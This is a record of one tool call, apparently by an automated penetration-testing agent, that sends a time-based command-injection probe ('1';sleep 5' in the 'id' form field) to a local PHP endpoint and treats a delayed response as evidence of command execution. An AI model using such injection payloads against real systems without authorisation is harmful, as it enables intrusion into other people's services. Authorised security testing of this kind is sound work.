# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, success when HTTP 200 returned; watch for response delay \u003e5s indicating command execution. If delay \u003c5s, time-based command injection likely not present.","directly_call_identifier":"test_sku_system_cmdi_sleep_final","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"id=1';sleep 5\u0026name=test\u0026description=test","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_system.php"}}
```

